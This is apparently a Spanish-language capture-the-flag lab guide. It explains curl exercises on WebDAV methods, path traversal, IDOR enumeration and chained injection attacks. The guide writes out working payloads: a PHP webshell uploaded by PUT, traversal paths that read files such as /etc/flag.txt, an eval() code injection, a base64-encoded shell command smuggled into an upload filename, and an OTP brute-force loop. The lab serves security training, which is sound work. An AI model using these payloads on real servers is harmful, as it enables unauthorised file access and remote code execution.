## 10. WebDAV: PUT, PROPFIND, COPY, MOVE, DELETE

### 77. Reto 07: OPTIONS

```bash
curl -si -X OPTIONS $U/dav/
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-X OPTIONS` | Pregunta los métodos | — |
| `-i` | Cabeceras | El cuerpo está vacío |

**Qué buscar en la salida.** `DAV: 1,2`, `Allow:` (sin PUT) y `X-Flag`.

**Errores típicos** (no son la solución):

```bash
curl -s -X OPTIONS $U/dav/
```

### 78. Reto 08: PUT con -T

```bash
echo hola > t.txt; curl -s -T t.txt $U/dav/prueba.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-T t.txt` | PUT con el fichero | 201 Created = escritura sin autenticar |

**Qué buscar en la salida.** `Resource /dav/prueba.txt has been created.` y la flag.

**Errores típicos** (no son la solución):

```bash
curl -s -X PUT $U/dav/prueba.txt
```

### 79. -T a un directorio

```bash
echo hola > t.txt; curl -sv -T t.txt $U/dav/
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `…/dav/` | URL acabada en / | curl completa el nombre |

**Qué buscar en la salida.** `> PUT /dav/t.txt HTTP/1.1`.

### 80. Reto 09: PROPFIND y Depth

```bash
curl -s -X PROPFIND -H 'Depth: 1' $U/dav/ | grep -oE 'FLAG\{[^}]+\}'
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-X PROPFIND` | Listado WebDAV | Ve ficheros ocultos |
| `-H 'Depth: 1'` | Profundidad 1 | Sin ella: 403 |
| `grep -oE 'FLAG\{[^}]+\}'` | Extrae la flag del XML | — |

**Qué buscar en la salida.** `<D:href>/dav/.flag` y la flag.

**Errores típicos** (no son la solución):

```bash
curl -s -X PROPFIND $U/dav/
```

### 81. Reto 10: COPY esquiva el 403

```bash
curl -s -X COPY -H "Destination: $U/dav/flag.txt" $U/dav/.flag; curl -s $U/dav/flag.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-X COPY` | Copia en el servidor | — |
| `-H "Destination: …"` | URL de destino | Dobles para expandir $U |
| `$U/dav/.flag` | URL de origen | Si falta: curl: (2) no URL specified |

**Qué buscar en la salida.** La flag dentro de flag.txt.

**Errores típicos** (no son la solución):

```bash
curl -s -X COPY -H "Destination: $U/dav/flag.txt"
curl -s $U/dav/.flag
```

### 82. Reto 11: MOVE y DELETE

```bash
curl -s -X POST $U/reset >/dev/null; curl -s -X MOVE -H "Destination: $U/dav/final.txt" $U/dav/borrador.txt; curl -si -X DELETE $U/dav/final.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-X MOVE` | Mueve (renombra) | — |
| `-X DELETE` | Borra | — |
| `-i` | Cabeceras del 204 | La flag va en X-Flag |

**Qué buscar en la salida.** `HTTP/1.1 204 No Content` y `X-Flag:`.

### 83. De escribir a ejecutar: webshell por PUT

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php; curl -s -T shell.php $U/dav/; curl -s -G --data-urlencode 'cmd=id' $U/dav/shell.php
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-T shell.php` | Sube la webshell | — |
| `-G --data-urlencode 'cmd=id'` | ?cmd=id bien codificado | Comandos con espacios llegan enteros |

**Qué buscar en la salida.** `uid=33(www-data)`.

## 11. Rutas: traversal y --path-as-is

### 84. Fichero estático

```bash
curl -s $U/r15/static/logo.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `/r15/static/` | Carpeta pública | — |

**Qué buscar en la salida.** `[logo del dojo]`.

### 85. curl limpia tus ../

```bash
curl -sv $U/r15/static/../privado/flag.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-v` | Ver la línea de petición | Lo que escribes ≠ lo que se envía |

**Qué buscar en la salida.** `> GET /r15/privado/flag.txt` (sin ../) y un 403.

### 86. Reto 15: --path-as-is

```bash
curl -s --path-as-is $U/r15/static/../privado/flag.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `--path-as-is` | No normaliza la ruta | Imprescindible en traversal por ruta |

**Qué buscar en la salida.** «Leído vía static/ (traversal)» y la flag.

**Errores típicos** (no son la solución):

```bash
curl -s $U/r15/static/../privado/flag.txt
```

### 87. Traversal codificado: %2e%2e

```bash
curl -s $U/r15/static/%2e%2e/privado/flag.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `%2e%2e` | .. codificado | Pasa la normalización del cliente y algunos filtros |

**Qué buscar en la salida.** La flag del reto 15.

### 88. Traversal en un parámetro

```bash
curl -s -G --data-urlencode 'f=../../../../etc/flag.txt' $U/leer
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `f=../../../../etc/flag.txt` | Sube 4 niveles | docs → html → www → var → / |

**Qué buscar en la salida.** La flag de lab-leer.

### 89. Filtro que borra ../ una vez

```bash
curl -s -G --data-urlencode 'f=....//....//....//....//opt/flag2.txt' $U/leer2
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `....//` | Tras el filtro queda ../ | Filtros de una pasada |

**Qué buscar en la salida.** La flag de lab-leer2.

**Errores típicos** (no son la solución):

```bash
curl -s -G --data-urlencode 'f=../../../../opt/flag2.txt' $U/leer2
```

## 12. Bucles y enumeración

### 90. Globbing de curl: [1-5]

```bash
curl -s "$U/idor/factura/[1-5]" | grep FLAG
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `[1-5]` | Rango en la URL | Enumerar IDs (IDOR) |
| `\| grep FLAG` | Filtra | — |

**Qué buscar en la salida.** La flag de la factura 3 (de otro cliente).

### 91. Bucle for de bash

```bash
for i in $(seq 1 5); do curl -s -o /dev/null -w "$i %{http_code}\n" $U/idor/factura/$i; done
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `for i in $(seq 1 5)` | Repite con i=1..5 | — |
| `-w "$i %{http_code}\n"` | id y código por línea | Dobles: $i se expande; %{…} no es de bash |

**Qué buscar en la salida.** 5 líneas `N 200`.

### 92. Guardar cada respuesta: -o "#1"

```bash
curl -s "$U/idor/factura/[1-3]" -o 'factura_#1.txt'; ls
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `-o 'factura_#1.txt'` | #1 = valor del rango | Evidencias ordenadas |

**Qué buscar en la salida.** `factura_1.txt  factura_2.txt  factura_3.txt`.

### 93. Fuerza bruta de un OTP

```bash
for c in $(seq -w 0 99); do curl -s "$U/otp?codigo=$c" | grep FLAG; done
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `seq -w 0 99` | 00..99 | Mismo ancho |
| `grep FLAG` | Solo el acierto | — |

**Qué buscar en la salida.** «OTP correcto» y la flag.

### 94. Extraer flags de cualquier respuesta

```bash
for n in 1 2 3; do curl -s $U/retos/$n | grep Endpoint; done
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `for n in 1 2 3` | Lista explícita | — |

**Qué buscar en la salida.** Tres líneas `Endpoint: http://…`.

## 13. Casos de CTF encadenados

### 95. eval(): cerrar la cadena e inyectar

```bash
curl -s -G --data-urlencode 'message=x";system("cat /etc/flag.txt");//' $U/vuln/mensaje
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `x"` | Cierra la cadena del echo | — |
| `;system("…");` | Ejecuta un comando | — |
| `//` | Comenta el "; del programador | Evita el error de sintaxis |
| `-G --data-urlencode` | Codifica " ; ( ) y espacios | — |

**Qué buscar en la salida.** `x` seguido de la flag de lab-leer.

**Errores típicos** (no son la solución):

```bash
curl -s -G --data-urlencode 'message=x";print_r($_ENV)' $U/vuln/mensaje
```

### 96. Inyección ciega por el nombre del fichero

```bash
echo hola > t.txt; B=$(echo -n 'cat /root/cmd_flag.txt>/var/www/html/uploads/r.txt' | base64 -w0); curl -s -F "file=@t.txt;filename=\"a.txt;echo $B|base64 -d|sh;#\"" $U/vuln/upload; curl -s $U/uploads/r.txt
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `base64 -w0` | Comando sin / | PHP no lo corta |
| `;echo …\|base64 -d\|sh;` | Decodifica y ejecuta en el servidor | — |
| `#` | Comenta el resto | — |
| `\"…\"` | Comillas dobles escapadas | Dentro de dobles de bash, curl recibe "…" |

**Qué buscar en la salida.** La flag de lab-inyeccion en r.txt.

### 97. Webshell completa: leer la flag

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php; curl -s -T shell.php $U/dav/; curl -s -G --data-urlencode 'cmd=ls /var/www/html' $U/dav/shell.php; curl -s -G --data-urlencode 'cmd=cat /var/www/html/flag_webshell.txt' $U/dav/shell.php
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `cmd=ls /var/www/html` | Explorar | — |
| `cmd=cat …` | Leer | — |

**Qué buscar en la salida.** La flag de lab-webshell.

### 98. Del backup al panel (cadena completa)

```bash
curl -sf $U/r03/backup/htpasswd.bak && curl -s -u 'admin:Tr0pic@l$un' $U/r03/private
```

| Parte | Qué hace | Por qué |
|---|---|---|
| `&&` | Encadena si el anterior va bien | -f hace que un 404 corte la cadena |

**Qué buscar en la salida.** El htpasswd y después la flag del reto 03.
